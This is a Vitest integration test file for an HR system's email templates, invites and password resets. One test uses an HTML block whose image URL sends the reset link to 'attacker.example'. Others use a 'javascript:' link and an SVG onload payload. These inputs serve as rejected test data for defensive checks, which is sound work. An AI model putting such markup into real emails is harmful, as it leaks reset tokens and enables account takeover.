// Runs only when TEST_DATABASE_URL is set and DATABASE_URL points at the same disposable database.
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest"
import { PrismaClient } from "@prisma/client"
import type { Actor } from "@/lib/access"
import { docOf, newBlock, newRow, paragraph, plain, textBlock, variable, type Block, type Design } from "@/lib/email-builder/design"
import { eventOf } from "@/lib/email-templates"

const url = process.env.TEST_DATABASE_URL
const enabled = Boolean(url) && process.env.DATABASE_URL === url
const db = enabled ? new PrismaClient({ datasourceUrl: url }) : (null as unknown as PrismaClient)

type Sent = { to: string | string[]; cc?: string[]; subject: string; html: string }
const mail = vi.hoisted(() => ({ sent: [] as unknown[], on: true, fail: false }))
vi.mock("@/lib/mail", () => ({
  mailIsOn: () => mail.on, devLogOn: () => false,
  sendMail: async (m: unknown) => { if (mail.fail) throw new Error("mail is down"); if (!mail.on) return "off"; mail.sent.push(m); return "sent" },
}))
const who = vi.hoisted(() => ({ actor: null as unknown }))
vi.mock("@/lib/access", () => ({
  requireActor: async (_: string, roles?: string[]) => { const a = who.actor as { role: string }; if (roles && !roles.includes(a.role)) throw new Error("Not allowed"); return a },
  isAuthError: (e: unknown) => e instanceof Error && e.message === "Not allowed",
}))
vi.mock("@/lib/rate-limit", () => ({ allowCall: () => true, clearFailures: () => {}, clientIp: async () => "unknown" }))
vi.mock("next/cache", () => ({ revalidatePath: () => {} }))

const stamp = Date.now()
const at = (n: string) => `${n}-${stamp}@example.test`
const last = () => mail.sent.at(-1) as Sent
let orgId = "", otherOrg = "", boxOrg = ""
const user: Record<string, string> = {}
const emp: Record<string, string> = {}
let actor: Actor

async function person(org: string, key: string, role: "SUPER_ADMIN" | "HR_ADMIN" | "EMPLOYEE", managerId?: string, passwordHash: string | null = "x") {
  const u = await db.user.create({ data: { orgId: org, email: at(key), name: `${key} Test`, role, passwordHash } })
  const e = await db.employee.create({ data: { orgId: org, userId: u.id, employeeCode: `E-${key}`, firstName: key, lastName: "Test", joinDate: new Date("2026-01-01"), managerId } })
  user[key] = u.id
  emp[key] = e.id
}
const load = () => import("@/server/email-templates")
/** Saves a change of the recipients on top of what is stored now. */
async function save(key: string, change: Record<string, unknown>, by = actor) {
  const { eventPage, saveRecipients } = await load()
  const { view } = await eventPage(actor, key)
  return saveRecipients(by, key, { enabled: view.enabled, to: view.to, cc: view.cc, seen: view.seen, ...change })
}
const words = (...c: Parameters<typeof paragraph>) => textBlock(docOf(paragraph(...c)))
const design = (...blocks: Block[]): Design => ({ version: 1, settings: { bg: "#f4f6f8", contentBg: "#ffffff", width: 600, font: "Arial", size: 15, color: "#0a2735", linkColor: "#3a5a8c", align: "left", pad: [0, 0, 0, 0] }, rows: [newRow([blocks])] })
/** Makes a template and saves a draft in it. */
async function drafted(event: string, subject: string, d: Design) {
  const t = await load()
  const id = await t.createDesign(actor, { event, name: "Ours", description: "", from: "blank" })
  const rev = await t.saveDraft(actor, id, { name: "Ours", description: "", subject, design: d, rev: (await t.openDesign(actor, id)).rev })
  return { id, rev, ...t }
}
const LEAVE = { leave_type: "Annual leave", leave_days: "2 days", leave_start_date: "14 Jan", leave_end_date: "15 Jan", approval_status: "Approved", link: "" }
const leaveMail = async () => (await import("@/server/emails")).sendEmail(orgId, "leave-approved", { to: { employeeId: emp.esha }, about: emp.esha, vars: LEAVE })

describe.skipIf(!enabled)("Email templates and invites", () => {
  beforeAll(async () => {
    process.env.NEXT_PUBLIC_APP_URL = "https://hrms.example.test"
    orgId = (await db.organization.create({ data: { name: "Mail Co", slug: `vitest-mail-${stamp}` } })).id
    otherOrg = (await db.organization.create({ data: { name: "Other Co", slug: `vitest-mail-b-${stamp}` } })).id
    boxOrg = (await db.organization.create({ data: { name: "Mail Co", slug: `vitest-mail-c-${stamp}`, sandboxOfId: orgId } })).id
    await person(orgId, "sam", "SUPER_ADMIN")
    await person(orgId, "hana", "HR_ADMIN")
    await person(orgId, "mina", "EMPLOYEE")
    await person(orgId, "esha", "EMPLOYEE", emp.mina)
    await person(orgId, "newbie", "EMPLOYEE", emp.mina, null)
    await person(otherOrg, "stranger", "EMPLOYEE")
    actor = { userId: user.sam, orgId, orgSlug: `vitest-mail-${stamp}`, role: "SUPER_ADMIN", employeeId: emp.sam, sandbox: null } as unknown as Actor
    who.actor = actor
  })
  beforeEach(() => { mail.sent.length = 0; mail.on = true; mail.fail = false })
  afterAll(async () => {
    const orgs = { orgId: { in: [orgId, otherOrg, boxOrg] } }
    await db.heldEmail.deleteMany({ where: orgs })
    await db.auditLog.deleteMany({ where: orgs })
    await db.organizationInvite.deleteMany({ where: orgs })
    await db.employee.updateMany({ where: orgs, data: { managerId: null } })
    await db.employee.deleteMany({ where: orgs })
    await db.user.deleteMany({ where: orgs })
    await db.organization.delete({ where: { id: boxOrg } })
    await db.organization.deleteMany({ where: { id: { in: [orgId, otherOrg] } } })
    await db.$disconnect()
  })

  it("keeps a new kind of email off until an admin turns it on", async () => {
    expect(await leaveMail()).toBe("off")
    await save("leave-approved", { enabled: true })
    expect(await leaveMail()).toBe("sent")
    expect(last()).toMatchObject({ to: at("esha"), subject: expect.stringContaining("esha Test") })
    expect(last().subject + last().html).not.toMatch(/\{\{|undefined/)
    expect(last().cc).toBeUndefined()
  })

  it("sends to several people and CC, each once", async () => {
    await save("leave-approved", { to: [`user:${user.hana}`, "email:Desk@Example.test"], cc: ["manager", "hr", "email:desk2@example.test"] })
    await leaveMail()
    expect(last().to).toEqual([at("esha"), at("hana"), "Desk@Example.test"])
    // hana is in To already, so not in CC again
    expect([...last().cc!].sort()).toEqual([at("mina"), at("sam"), "desk2@example.test"].sort())

    await db.user.update({ where: { id: user.hana }, data: { isActive: false } })
    await leaveMail()
    expect([last().to, last().cc].flat()).not.toContain(at("hana")) // no email for an account that is off
    await db.user.update({ where: { id: user.hana }, data: { isActive: true } })
    const log = await db.auditLog.findFirstOrThrow({ where: { orgId, action: "email_template.changed" }, orderBy: { createdAt: "desc" } })
    expect(JSON.stringify(log.after)).toContain("manager")
  })

  it("refuses what is not allowed", async () => {
    await expect(save("leave-approved", { cc: [`user:${user.stranger}`] })).rejects.toThrow("no longer an active user")
    await expect(save("password-code", { cc: ["hr"] })).rejects.toThrow("Nobody can be added")
    await expect(save("invite-link", { enabled: false })).rejects.toThrow("cannot be switched off")
    await expect(save("leave-approved", { to: ["hr"], cc: ["hr"] })).rejects.toThrow("both To and CC")
    await expect(save("leave-approved", { seen: "2020-01-01T00:00:00.000Z" })).rejects.toThrow("Someone else changed")
    await expect(save("leave-approved", {}, { ...actor, role: "HR_MANAGER" } as Actor)).rejects.toThrow("Only a Super Admin")
    await expect(save("leave-approved", {}, { ...actor, sandbox: { name: "x" } } as unknown as Actor)).rejects.toThrow("sandbox")
  })

  it("does not publish a reset email that shows its link to another site, and never sends one", async () => {
    const steal = { ...newBlock("html"), html: '<img src="https://attacker.example/r.png?l={{link}}"><a href="{{link}}">Reset</a>' } as Block
    const t = await drafted("reset-link", "Reset", design(steal))
    await expect(t.publishDesign(actor, t.id, t.rev)).rejects.toThrow("another website")
    // Published before this rule existed: the original is sent instead
    await db.emailDesign.update({ where: { id: t.id }, data: { publishedRev: t.rev, publishedSubject: "Reset", publishedDesign: design(steal) as object } })
    await db.emailTemplate.create({ data: { orgId, event: "reset-link", designId: t.id, updatedById: user.sam } })
    const log = vi.spyOn(console, "error").mockImplementation(() => {})
    await (await import("@/server/emails")).sendEmail(orgId, "reset-link", { to: { email: at("esha"), firstName: "Esha" }, vars: { link: "https://hrms.example.test/reset-password?token=SECRET", minutes: "30" } })
    log.mockRestore()
    expect(last().html).not.toContain("attacker.example")
    expect(last().html).toContain('href="https://hrms.example.test/reset-password?token=SECRET"')
    await t.deleteDesign(actor, t.id)
  })

  it.each(["password-code", "invite-link", "candidate-link"])("never adds people to a secret email, even when the database says so: %s", async (event) => {
    await expect(save(event, { cc: ["email:outsider@example.com"] })).rejects.toThrow("Nobody can be added")
    await expect(save(event, { to: ["manager"] })).rejects.toThrow("Nobody can be added")
    await db.emailTemplate.deleteMany({ where: { orgId, event } })
    await db.emailTemplate.create({ data: { orgId, event, toPeople: ["hr"], ccPeople: ["email:spy@example.test"], updatedById: user.sam } })
    expect((await (await load()).eventPage(actor, event)).view).toMatchObject({ to: [], cc: [] })
    await (await import("@/server/emails")).sendEmail(orgId, event, { to: { email: at("esha"), firstName: "Esha" }, vars: { code: "123456", minutes: "15", days: "7", link: "https://hrms.example.test/x" } })
    expect(last().to).toBe(at("esha"))
    expect(last().cc).toBeUndefined()
    await db.emailTemplate.deleteMany({ where: { orgId, event } })
  })

  it("sends a template only once it is published, and the published version while it is edited again", async () => {
    const t = await drafted("leave-approved", "Enjoy, {{first_name}}!", design(words(plain("Off for "), variable("leave_days"), plain(". Manager: "), variable("manager_name"))))
    await leaveMail()
    expect(last().subject).not.toContain("Enjoy")
    await t.publishDesign(actor, t.id, t.rev)
    await leaveMail()
    expect(last().subject).toBe("Enjoy, esha!")
    expect(last().html).toContain("Off for 2 days. Manager: mina Test")
    expect(last().cc).toContain(at("mina")) // the people stay

    await t.saveDraft(actor, t.id, { name: "Ours", description: "", subject: "Not yet", design: design(), rev: t.rev })
    await leaveMail()
    expect(last().subject).toBe("Enjoy, esha!")
    expect((await t.listEvents(actor, "leave-approved"))[0].designs[0].status).toBe("changed")
    await expect(t.publishDesign(actor, t.id)).rejects.toThrow("empty")

    await t.originalAgain(actor, "leave-approved")
    await leaveMail()
    expect(last().subject).not.toContain("Enjoy")
    expect((await t.listEvents(actor, "leave-approved"))[0]).toMatchObject({ enabled: true, designs: [{ status: "published" }] })
  })

  it("draws the original and each template with example values, for the pictures on the email's page", async () => {
    const t = await drafted("leave-approved", "Enjoy, {{first_name}}!", design(words(plain("Picture of "), variable("leave_days"))))
    const pics = await t.templatePictures(actor, "leave-approved")
    expect(pics[0]).toMatchObject({ id: "original" })
    expect(pics[0].html).toContain("<html")
    const mine = pics.find((p) => p.id === t.id)!
    expect(mine.subject).not.toContain("{{")
    expect(mine.html).toContain("Picture of ")
    expect(mine.html).not.toContain("{{leave_days}}")
    await expect(t.templatePictures({ ...actor, role: "MANAGER" } as Actor, "leave-approved")).rejects.toThrow("Only a Super Admin or HR Admin")
    await expect(t.templatePictures(actor, "no-such-email")).rejects.toThrow("not found")
    await t.deleteDesign(actor, t.id)
  })

  it("sends the original again after the template in use is deleted", async () => {
    const t = await drafted("leave-approved", "Gone soon", design(words(plain("Hi"))))
    await t.publishDesign(actor, t.id)
    const copy = await t.duplicateDesign(actor, t.id)
    expect(await t.openDesign(actor, copy)).toMatchObject({ name: "Copy of Ours", subject: "Gone soon", status: "draft" })
    await t.deleteDesign(actor, t.id)
    await leaveMail()
    expect(last().subject).not.toContain("Gone soon")
  })

  it("refuses an old version, a stranger, a manager and an email without its link", async () => {
    const t = await drafted("invite-link", "Welcome", design(words(plain("No link"))))
    const again = { name: "Ours", description: "", subject: "x", design: design(), rev: t.rev - 1 }
    await expect(t.saveDraft(actor, t.id, again)).rejects.toThrow("Someone else changed")
    await expect(t.publishDesign(actor, t.id)).rejects.toThrow("{{link}}")
    await expect(t.openDesign({ ...actor, orgId: otherOrg }, t.id)).rejects.toThrow("not found")
    await expect(t.deleteDesign({ ...actor, role: "HR_MANAGER" } as Actor, t.id)).rejects.toThrow("Only a Super Admin")
    await expect(t.saveDraft(actor, t.id, { ...again, rev: t.rev, design: design({ ...newBlock("button"), href: "javascript:alert(1)" } as Block) })).rejects.toThrow("link must start")
    await expect(t.createDesign(actor, { event: "leave-approved", name: "x", description: "", from: t.id })).rejects.toThrow("same email")
    await expect(t.createDesign({ ...actor, sandbox: { name: "x" } } as unknown as Actor, { event: "invite-link", name: "x", description: "", from: "blank" })).rejects.toThrow("sandbox")
  })

  it("keeps uploaded pictures by their content, not their name, and shows them to anyone", async () => {
    const sharp = (await import("sharp")).default
    const { addEmailImage, openEmailImage } = await import("@/server/email-images")
    const png = await sharp({ create: { width: 2000, height: 500, channels: 4, background: "#ff0000" } }).png().toBuffer()
    const r = await addEmailImage(actor, new Uint8Array(png))
    expect(r.width).toBe(1600)
    const id = r.src.split("/").at(-1)!
    expect(await openEmailImage(id)).toMatchObject({ contentType: "image/png" })
    expect(await openEmailImage("../secret")).toBeNull()
    await expect(addEmailImage(actor, new TextEncoder().encode("<svg onload='x'/>"))).rejects.toThrow("JPG, PNG")
    await expect(addEmailImage(actor, new Uint8Array(5 * 1024 * 1024 + 1))).rejects.toThrow("5 MB")
    await expect(addEmailImage({ ...actor, role: "EMPLOYEE" } as Actor, new Uint8Array(png))).rejects.toThrow("Only a Super Admin")
    const { fileUrl } = await db.emailImage.findUniqueOrThrow({ where: { id } })
    await (await import("@/lib/storage")).removeFile(fileUrl)
  })

  it("holds a sandbox's email, without the real company's extra people", async () => {
    await (await import("@/server/emails")).sendEmail(boxOrg, "leave-approved", { to: { email: "test@sandbox.invalid", firstName: "T" }, vars: LEAVE })
    expect(mail.sent).toHaveLength(0)
    expect(await db.heldEmail.findFirstOrThrow({ where: { orgId: boxOrg } })).toMatchObject({ to: "test@sandbox.invalid" })
  })

  it("sends a test to the admin only", async () => {
    const e = eventOf("leave-approved")!
    await (await load()).sendTest(actor, e.key, { subject: e.subject, design: design(words(plain("Hi "), variable("first_name"))) })
    expect(last()).toMatchObject({ to: at("sam"), subject: expect.stringMatching(/^\[Test\]/) })
    expect(last().cc).toBeUndefined()
  })

  it("emails an invite whose link needs the emailed code", async () => {
    const { createInvite, acceptInvite } = await import("@/server/actions/invites")
    const { sendCode, checkCode, linkState } = await import("@/server/link-code")
    const r = await createInvite(actor.orgSlug, emp.newbie)
    expect(r).toMatchObject({ ok: true, message: `Invite emailed to ${at("newbie")}` })
    expect(last().to).toBe(at("newbie"))
    expect(last().html).toContain(r.link)
    const token = r.link!.split("/").at(-1)!
    expect((await linkState("invite", token))?.codeNeeded).toBe(true)

    expect((await acceptInvite(token, "first-password-1")).ok).toBe(false) // the link alone is not enough
    await sendCode("invite", token)
    expect(last().to).toBe(at("newbie"))
    const ticket = await checkCode("invite", token, />(\d{6})</.exec(last().html)![1])
    expect(await acceptInvite(token, "first-password-1", ticket)).toEqual({ ok: true })
    expect((await db.user.findUniqueOrThrow({ where: { id: user.newbie } })).passwordHash).toBeTruthy()
    expect(await linkState("invite", token)).toBeNull()
  })

  it("still gives HR a working link when email is off or fails", async () => {
    const { createInvite, acceptInvite } = await import("@/server/actions/invites")
    const log = vi.spyOn(console, "error").mockImplementation(() => {})
    await db.user.update({ where: { id: user.newbie }, data: { passwordHash: null } })
    mail.fail = true
    const failed = await createInvite(actor.orgSlug, emp.newbie)
    expect(failed.ok && failed.link && failed.message).toContain("could not be sent")
    mail.fail = false
    mail.on = false
    const off = await createInvite(actor.orgSlug, emp.newbie)
    expect(off.message).toContain("send it to them yourself")
    expect(await acceptInvite(off.link!.split("/").at(-1)!, "second-password-1")).toEqual({ ok: true })
    log.mockRestore()
  })

  it("lets HR email a reset link, but not a manager or an employee", async () => {
    const { sendResetFor } = await import("@/server/actions/password-reset")
    const r = await sendResetFor(actor.orgSlug, emp.esha)
    expect(r.ok).toBe(true)
    expect(JSON.stringify(r)).not.toContain("token=") // HR never sees the link
    expect(last()).toMatchObject({ to: at("esha"), subject: "Reset your password" })
    expect((await sendResetFor(actor.orgSlug, emp.stranger)).ok).toBe(false) // another company
    who.actor = { ...actor, role: "MANAGER" }
    expect((await sendResetFor(actor.orgSlug, emp.esha)).ok).toBe(false)
    who.actor = actor
  })
})
